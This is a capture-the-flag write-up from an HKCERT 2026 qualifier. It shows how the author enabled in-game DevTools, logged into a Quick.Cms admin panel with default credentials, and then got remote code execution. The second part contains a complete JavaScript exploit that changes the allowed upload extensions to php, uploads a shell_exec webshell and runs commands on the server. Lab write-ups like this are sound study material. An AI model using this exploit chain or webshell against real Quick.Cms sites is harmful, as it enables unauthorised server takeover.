

> [!note] Disclaimer
> This is part of the HKCERT 2026 Qualifier Round
>Solver: KZephr

------
## Part 1: Login As Admin
The system must be using something to host the website for the Upcoming Events... Try to gain access to it!

The challenge is located at the top-left corner of the room, on the right side of the map.

![[Backup/WriteUps/HKCERT/final_submitted/image/writeup-1-location.png|416]]
*Figure 1: Challenge location in the room.*

After loading in, we can see 2 posters of an event. To start, I got the idea from my teammate that we can get a devtool into the game. I used dnSpy (https://github.com/dnSpyEx/dnSpy) to do all the modding for this game.

In `CTFGame.Webview.dll` there is a class `UwbWebviewEngine.Configure` that hard-codes the line `client.remoteDebugging = false`. So we edit it to `true`. This turns on Chromium's remote debugging for the in-game browser. After that we grab our debugging token via

```
http://127.0.0.1:[port]/json/list
```

It will print a bunch of lines but we only care about the last one:

```
"webSocketDebuggerUrl": "ws://127.0.0.1:[port]/devtools/page/[token]"
```

Now we can take that token and open our devtool via

```
http://127.0.0.1:[port]/devtools/inspector.html?ws=127.0.0.1:[port]/devtools/page/[token]
```

![[Backup/WriteUps/HKCERT/final_submitted/image/writeup-1-frontpage.png|520]]
*Figure 2: The Upcoming Events front page, opened through DevTools.*

After opening it in the browser, we're greeted with the same posters we saw in the game. On one of the posters there's a QR code that links to a YouTube channel: https://www.youtube.com/@404-unauthorized. The channel itself has no videos or profile picture, but in the channel description there's an email:

```
email: contextgrave-admin@chal.sh
```

Since this challenge wants us to log in as admin, there must be a login page hidden somewhere. My first guess was to look for `admin.php` and other common paths using:

```
for (const p of ['admin.php','admin/','database/','files/','files/backup/','robots.txt','install/','_office/','config.php','database/config.php']) {
  const r = await fetch(p, {redirect:'manual'});
  const t = r.type === 'opaqueredirect' ? '' : await r.text();
  console.log(p, '->', r.status || 'REDIRECT', t.length, 'bytes |', t.slice(0,120).replace(/\s+/g,' '));
}
```

The 2 that returned 200 were `admin.php` and `files/`.

![[Backup/WriteUps/HKCERT/final_submitted/image/writeup-1-paths.png|386]]
*Figure 3: Path discovery results.*

From the page's HTML we can see the site is running Quick.Cms (the `generator` meta says v6.8, and the admin login footer reads v6.8.1). I ignored this at first, but it turned out to be a lot more relevant later when I started looking for RCE. For now we just want the login page, so I head to `admin.php` with:

```
location.href = '/admin.php'
```

![[Backup/WriteUps/HKCERT/final_submitted/image/writeup-1-adminlogin.png|464]]
*Figure 4: Quick.Cms admin login page.*

This is where the email from earlier becomes relevant. We don't know the password yet, so I tried the default Quick.Cms admin password, `admin`:

```
email: contextgrave-admin@chal.sh
password: admin
```

Which surprisingly worked on the first try (even though this would be the last thing that ever worked on the first try throughout the entire comp).

![[Backup/WriteUps/HKCERT/final_submitted/image/writeup-1-dashboard.png|481]]
*Figure 5: Admin dashboard after logging in.*

After exploring the different tabs I head into the `Pages` tab. There we can open the Upcoming Events page and find the flag.

![[Backup/WriteUps/HKCERT/final_submitted/image/writeup-1-flag.png|480]]
*Figure 6: Flag hidden in the Upcoming Events page.*

```
hkcert26{L0gg3d_1n_as_Adm1n!_e79571331aaac7fa7d7a47426b9561ff}
```

-------
## Part 2: Attack the CMS
With admin access, you may be able to gain further access

Continuing from the previous challenge "Login As Admin". We now have access to the Quick.Cms admin panel (branded OpenSolution). After poking around, I noticed that we can't reach any outside links (support, plugin extensions, etc.) and that there are 3 ways to put content into the site:
1. Pages (New page)
2. Sliders (New slider)
3. Languages (New language / upload a language pack)

Judging from the achievement description, I assumed we need to somehow get RCE or reach the database. My first ideas were the Quick.Cms authenticated language-pack exploit and stored XSS. Where the XSS did fire, but it wasn't the right direction for the solution (I initially thought triggering it might automatically give us the achievement). 

While testing those, I played with the file-upload feature on a page. I found that executable types like `.php`, `.phar`, `.phtml`, `.php5`, and `.htaccess` were all blocked and failed to upload. But a double-extension name like `shell.php.png` uploaded fine. Though it just gets shown as a static image, so it won't execute. That alone wasn't the right direction, but it tells us the block might be an **extension allowlist**, which means there's probably a config value controlling it.

So instead of working blind, I downloaded the Quick.Cms v6.8 source from its site and go through it to see what we were missing. I found that `templates/admin/settings.php` calls `saveVariables($_POST, 'database/config.php')` which overwrites any existing `$config['...']` line from arbitrary POST keys. This include the `allowed_not_image_extensions`. These values go through `changeSpecialChars` which encodes `|`, so we have to set a single extension `php`, not a pipe-separated list (learned that the hard way after the first run failed).

From there, `/admin.php?p=ajax-files-upload&sFileName=<name>` -> `uploadFile()` now passes the extension check and writes the raw `php://input` body to `files/<name>.php`. Opening `/files/<name>.php` executes it, and we get RCE as `apache`.

Open the admin panel, then paste this into the DevTools console (the script fetches `/admin.php?p=settings` itself, so you just need to be on the site). I usually have to run it twice since the first run can fire before the settings change is saved:

```
(async () => {
  const D = h => new DOMParser().parseFromString(h,'text/html');
  let tok = document.querySelector('[name=sCsrfToken]')?.value
         || D(await (await fetch('/admin.php?p=settings',{credentials:'same-origin'})).text()).querySelector('[name=sCsrfToken]')?.value;
  let fd = new FormData(); fd.set('sCsrfToken',tok); fd.set('allowed_not_image_extensions','php'); fd.set('sOption','save');
  await fetch('/admin.php?p=settings',{method:'POST',body:fd,credentials:'same-origin',redirect:'manual'});
  const n = 'w'+Date.now()+'.php';
  await fetch('/admin.php?p=ajax-files-upload&sFileName='+n,{method:'POST',credentials:'same-origin',body:'<?php echo shell_exec($_GET["c"]);'});

  // raw() returns the string; run() pretty-prints it (newlines render)
  window.raw = async c => (await (await fetch('/files/'+n+'?c='+encodeURIComponent(c),{credentials:'same-origin'})).text());
  window.run = async c => { console.log(await window.raw(c)); };

  console.log('shell ready ->', n);
  await run('id');
})();
```

![[Backup/WriteUps/HKCERT/final_submitted/image/writeup-2-getshell.png|317]]
*Figure 7: Webshell uploaded and `id` confirming RCE as apache.*

We test the shell by listing the web root and the filesystem root:
```
await run("ls -la / ..;")
```

![[Backup/WriteUps/HKCERT/final_submitted/image/writeup-2-filelist.png|345]]
*Figure 8: Directory listing; `local.txt` sits at the filesystem root.*

The file that stood out was `/local.txt` which we have read permission on, so we cat it out:
```
await run('cat /local.txt')
```

![[Backup/WriteUps/HKCERT/final_submitted/image/writeup-2-flag.png|450]]
*Figure 9: Reading the flag.*

And we got the flag
```
hkcert26{3xpl0it1ng_RCE_0_D4y_e4cf60a833d12a250123be84e8a925cf}
```

## Summary
```
Login as admin (default cred)
  -> Settings overwrites allowed_not_image_extensions = php
  -> upload a PHP webshell via ajax-files-upload
  -> RCE as apache
  -> cat /local.txt
```
